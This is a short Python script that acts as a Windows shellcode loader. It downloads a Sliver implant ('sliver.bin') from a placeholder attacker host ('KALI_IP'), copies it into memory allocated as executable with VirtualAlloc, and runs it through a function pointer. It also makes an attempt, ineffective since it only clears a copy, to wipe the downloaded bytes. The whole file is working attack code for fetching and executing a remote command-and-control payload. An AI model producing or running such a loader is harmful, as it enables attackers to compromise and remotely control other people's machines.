import ctypes
import urllib.request

# Define Windows API Constants
MEM_COMMIT = 0x1000
MEM_RESERVE = 0x2000
PAGE_EXECUTE_READWRITE = 0x40

def main():
    # 1. Download the payload from the network
    url = "http://KALI_IP/sliver.bin"
    try:
        with urllib.request.urlopen(url) as response:
            charcode = response.read()
    except Exception as e:
        print(f"Failed to download payload: {e}")
        return

    payload_len = len(charcode)
    if payload_len == 0:
        print("Downloaded payload is empty.")
        return

    # 2. Load the necessary Windows DLLs
    kernel32 = ctypes.windll.kernel32
    
    # 3. Allocate memory inside the current process
    # VirtualAlloc(LPVOID lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD flProtect)
    kernel32.VirtualAlloc.restype = ctypes.c_void_p
    kernel32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.c_ulong]
    
    addr = kernel32.VirtualAlloc(
        0, 
        payload_len, 
        MEM_COMMIT | MEM_RESERVE, 
        PAGE_EXECUTE_READWRITE
    )
    
    if not addr:
        print("Memory allocation failed.")
        return

    # 4. Copy the payload bytes into the allocated memory space
    # RtlMoveMemory / memmove can be handled natively by ctypes.memmove
    ctypes.memmove(addr, charcode, payload_len)

    # 5. Overwrite the original downloaded variable in memory (Zeroing out)
    # Note: Python strings/bytes are immutable, so we overwrite a mutable bytearray representation
    mutable_buffer = bytearray(charcode)
    for j in range(len(mutable_buffer)):
        mutable_buffer[j] = 0

    # 6. Execute the payload by casting the memory address to a function pointer
    # void function with no arguments
    func_type = ctypes.WINFUNCTYPE(None)
    execute_payload = func_type(addr)
    
    # Call the function pointer to jump execution to the memory address
    execute_payload()

if __name__ == "__main__":
    main()
